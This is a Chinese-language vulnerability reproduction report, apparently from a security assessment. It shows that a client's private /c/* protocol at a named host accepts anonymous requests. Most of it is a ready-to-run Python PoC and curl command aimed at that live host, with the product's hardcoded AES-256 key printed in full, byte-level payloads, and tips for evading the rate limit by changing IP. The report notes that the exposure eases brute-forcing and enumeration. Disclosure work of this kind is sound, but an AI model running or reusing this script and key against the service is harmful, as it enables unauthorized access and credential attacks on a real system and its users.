# 自研客户端私有协议 /c/* 匿名复现（protobuf + AES-256-ECB + BZip2）

## 0. 结论与定位

- 入口：`POST https://<HOST>/c/<cmd>?_=<epoch_ms>&t=<epoch_ms>`
- 两种内容类型，服务端都正常解码：
  - `application/x-protobuf+plain` —— body 就是裸 protobuf
  - `application/x-protobuf+ab` —— body = `AES-256-ECB-PKCS7( BZip2(level 5)(裸 protobuf) )`
- 密钥：32 字节 UTF-8 字符串，硬编码在客户端 IL（`166.exe` / `Venus.Common.dll`，类 `G.GR::A()` 返回）。**该密钥是产品级常量，不是用户凭据**，但按凭据保管。
- 准入模型：服务端只看"能否正确解码"，无签名、无时间戳校验、无设备指纹、无 token。因此不装客户端即可匿名构造任意 `/c/*` 请求。
- 已验证命令：`/c/l`(Login)、`/c/la`(GetLoginAddress)；同信封可套 `/c/we`、`/c/oa`、`/c/ce` 等同族命令。

## 1. 前置条件

1. 网络直连可达目标（本机 TUN/全局代理会造成假阴性：`trust_env=False`、`--noproxy '*'`）。
2. 已知硬编码协议密钥 `K1`（32 字节，AES-256-ECB）。
3. 无需任何账号 / 会话 / 客户端安装。
4. 频控严格：**4 发 / 10 分钟 / IP**。一次验证就把 4 发用在刀刃上，间隔 ≥3.6s，超了会拿到 4xx/空响应而非协议结论。

## 2. 请求真值（字节级）

### 2.1 `/c/l` +plain —— 41 字节裸 protobuf

字段编排（field:type=value）：

```
1:string = "<user_name>"
2:string = "<password>"      # 任意值即可，本步只证明解码器绑定
6:varint = 5                 # 客户端类型/渠道
7:string = "<product_name>"
8:string = "<product_version>"
9:bool   = true
```

实测 body hex（测试值，非真实凭据）：

```
0a0b76393535333931343036
12145a7a392172616e645772306e675f39393178797a
3005
3a09626d77303830393233
4206 322e31382e30
4801
```

响应（HTTP 200，41B）：

```
08 c0b802          field1 varint = 40000   (业务失败码)
12 21 <33B UTF-8>  field2 = "账号不存在或者密码错误"
... 尾部另有业务子码字节（本材料记为 4002，语义未定，勿硬解读）
```

判读：能拿到结构化 protobuf 错误码 + 中文文案 = 服务端确实解码并进了业务层，协议面成立（不需要登录成功）。

### 2.2 `/c/l` +ab —— 同 body 加密

```
body = AES-256-ECB-PKCS7( BZip2(level=5, 上面的 41B 明文) )
key  = UTF8("pqQ4zEafHEGIQLXom8ZhCsZxbXjZU0ge")   # 32B
Content-Type / Accept: application/x-protobuf+ab
```

实测：HTTP 200，96B 密文；离线 `AES-256-ECB 解密 → unpad → BZip2 解压` 得到与 2.1 逐字节相同的 41B。这一步是 K1 的在线确权。

### 2.3 `/c/la` +plain —— 空体

```
POST /c/la?_=<ms>&t=<ms>
Content-Type: application/x-protobuf+plain
Content-Length: 0
```

响应：HTTP 200，`08 a09c01` → field1 varint = **20000（成功码）**。匿名拿到成功码 = 认证面缺失的直接证据。

### 2.4 `/c/la` +ab —— 空体加密

```
body = AES-256-ECB-PKCS7(BZip2(b""))   # 48B 密文
```

响应：HTTP 200，48B；K1 解密 + BZip2 → 同一 `08a09c01`。两条信封在同命令上结论一致，说明复现不依赖客户端形态。

## 3. 复现脚本

```python
#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
自研客户端私有协议 /c/* 匿名复现（+plain 与 +ab 双信封）
依赖: pip install requests pycryptodome
用法: python s123321_c_private_protocol_poc.py                # 4 发（P1..P4）
      python s123321_c_private_protocol_poc.py decode resp.bin
注意: 目标频控 4 发/10 分钟/IP，脚本已内置 3.6s 间隔，不要加发。
"""
import bz2, sys, time, binascii
import requests
from Crypto.Cipher import AES
from Crypto.Util.Padding import pad, unpad

HOST = "https://s123321.com"
KEY  = b"pqQ4zEafHEGIQLXom8ZhCsZxbXjZU0ge"   # 32B -> AES-256-ECB，来自客户端 IL
UA   = ("Mozilla/5.0 (Windows NT 10.0; WOW64) AppleWebKit/537.36 "
        "(KHTML, like Gecko) Chrome/62.0.3202.9 Safari/537.36")

S = requests.Session()
S.trust_env = False       # 不读 HTTP(S)_PROXY / .netrc，必须直连
S.verify = False

# ---------- protobuf 极简编码 ----------
def varint(n):
    out = b""
    while True:
        b = n & 0x7F
        n >>= 7
        if n:
            out += bytes([b | 0x80])
        else:
            return out + bytes([b])

def f_str(field, s):
    b = s.encode() if isinstance(s, str) else s
    return varint(field << 3 | 2) + varint(len(b)) + b

def f_varint(field, n):
    return varint(field << 3 | 0) + varint(n)

# ---------- 信封 ----------
def ab_enc(plain: bytes) -> bytes:
    return AES.new(KEY, AES.MODE_ECB).encrypt(pad(bz2.compress(plain, 5), 16))

def ab_dec(blob: bytes) -> bytes:
    return bz2.decompress(unpad(AES.new(KEY, AES.MODE_ECB).decrypt(blob), 16))

# ---------- 响应解析（顶层字段，够用） ----------
def rd_varint(buf, i):
    n = s = 0
    while True:
        b = buf[i]; i += 1
        n |= (b & 0x7F) << s; s += 7
        if not b & 0x80:
            return n, i

def dump(buf):
    i, out = 0, []
    while i < len(buf):
        tag, i = rd_varint(buf, i)
        f, wt = tag >> 3, tag & 7
        if wt == 0:
            v, i = rd_varint(buf, i)
            out.append("#%d varint=%d" % (f, v))
        elif wt == 2:
            ln, i = rd_varint(buf, i)
            v = buf[i:i + ln]; i += ln
            try:
                out.append("#%d str=%r" % (f, v.decode()))
            except UnicodeDecodeError:
                out.append("#%d bytes=%s" % (f, binascii.hexlify(v).decode()))
        else:
            return out + ["<wt %d 未解析>" % wt]
    return out

def login_body(user="v955391406", pwd="Zz9!randWr0ng_991xyz"):
    # 任意测试值即可；本步只证明解码器绑定
    return (f_str(1, user) + f_str(2, pwd) + f_varint(6, 5) +
            f_str(7, "bmw080923") + f_str(8, "2.18.0") + f_varint(9, 1))

def qs(path):
    ms = int(time.time() * 1000)
    return "%s%s?_=%d&t=%d" % (HOST, path, ms, ms)

def send(path, body, mode):
    return S.post(qs(path), data=body, timeout=25, headers={
        "User-Agent": UA,
        "Content-Type": "application/x-protobuf+" + mode,
        "Accept":       "application/x-protobuf+" + mode,
    })

def main():
    if len(sys.argv) > 2 and sys.argv[1] == "decode":
        blob = open(sys.argv[2], "rb").read()
        print("[raw]", binascii.hexlify(blob).decode())
        try:
            print("[ab ]", dump(ab_dec(blob)))
        except Exception as e:
            print("[plain]", dump(blob), "| ab 解密失败:", e)
        return

    body = login_body()
    print("[P1] /c/l +plain  req:", binascii.hexlify(body).decode())
    r = send("/c/l", body, "plain")
    print("     ", r.status_code, len(r.content),
          binascii.hexlify(r.content).decode(), dump(r.content))
    time.sleep(3.6)

    enc = ab_enc(body)
    print("[P2] /c/l +ab     req:", len(enc), "B")
    r = send("/c/l", enc, "ab")
    print("     ", r.status_code, len(r.content), binascii.hexlify(r.content).decode())
    try:
        dec = ab_dec(r.content)
        print("      decrypt ->", binascii.hexlify(dec).decode(), dump(dec))
    except Exception as e:
        print("      decrypt FAILED:", e)
    time.sleep(3.6)

    print("[P3] /c/la +plain")
    r = send("/c/la", b"", "plain")
    print("     ", r.status_code, binascii.hexlify(r.content).decode(), dump(r.content))
    time.sleep(3.6)

    print("[P4] /c/la +ab")
    r = send("/c/la", ab_enc(b""), "ab")
    print("     ", r.status_code, len(r.content))
    try:
        dec = ab_dec(r.content)
        print("      decrypt ->", binascii.hexlify(dec).decode(), dump(dec))
    except Exception as e:
        print("      decrypt FAILED:", e)

if __name__ == "__main__":
    main()
```

curl 单发（等价写法，便于嵌进别的脚本）：

```bash
# P3：最省请求量的"匿名打通"判据（1 发即可定性）
curl.exe -sk --noproxy '*' --http1.1 \
  -H 'Content-Type: application/x-protobuf+plain' \
  -H 'Accept: application/x-protobuf+plain' \
  --data-binary '' \
  "https://s123321.com/c/la?_=$(date +%s000)&t=$(date +%s000)" \
  -o resp_la.bin -w '%{http_code} %{size_download}\n'
xxd -p resp_la.bin        # 期望 08a09c01
```

## 4. 判据（缺一不可）

1. `/c/la` +plain 空体 → HTTP 200 且 body 前 5 字节 `08 a0 9c 01`（field1 varint=20000）。
2. `/c/la` +ab → 200，且用 K1 解密+BZip2 后得到同一 5 字节。
3. `/c/l` +plain 任意错误凭据 → 200 且能解析出 field1 varint（如 40000）+ 一条 UTF-8 业务文案（证明解码器与业务层绑定，而不是静态页/WAF 拦截页）。
4. `/c/l` +ab → 200，K1 解密+BZip2 后与第 3 步输出**逐字节一致**（证明密钥正确且服务端走同一逻辑）。

任何一步不成立先怀疑：代理/TUN 污染、频控打穿、Host/SNI 不对、Content-Type 写错（`+plain` 与 `+ab` 必须与 body 形态匹配）。

## 5. 常见失败原因

| 现象 | 根因 |
|---|---|
| 4xx / 空 body / 连接被断 | 频控（4 发/10 分钟/IP）已打穿；换 IP 或等窗口 |
| 200 但返回 HTML/封禁页 | 走了本机代理或 CDN 边缘拦截页，不是应用响应；加 `--noproxy '*'`、`trust_env=False` |
| `+ab` 解密报 padding/CRC 错 | 顺序搞反（应先 AES 解密再 BZip2 解压；加密时先 BZip2 再 AES）；或 key 取了 hex 而非 UTF-8 32 字节 |
| `+plain` 返回 415 / 被当 JSON 解 | `Content-Type` 与 `Accept` 必须都是 `application/x-protobuf+plain` |
| SNI/IP 直连报 TLS 错 | 必须用真实域名 Host，别直接用 IP |
| 解出的 field1 与预期不符 | 响应可能是 `+ab` 信封，先按对应 mode 解，再 parse |

## 6. 影响与边界

- 已证：匿名可复现客户端私有协议、调用 GetLoginAddress 拿到成功码。等同于把整个 `/c/*` 命令面（登录、线路、订单、客服等）暴露给无客户端攻击者，后续爆破/枚举成本大幅下降。
- 未证：具体业务数据越权、凭据爆破成功、命令面里存在可写敏感操作。这些需按命令逐个验证，不要从本条直接外推。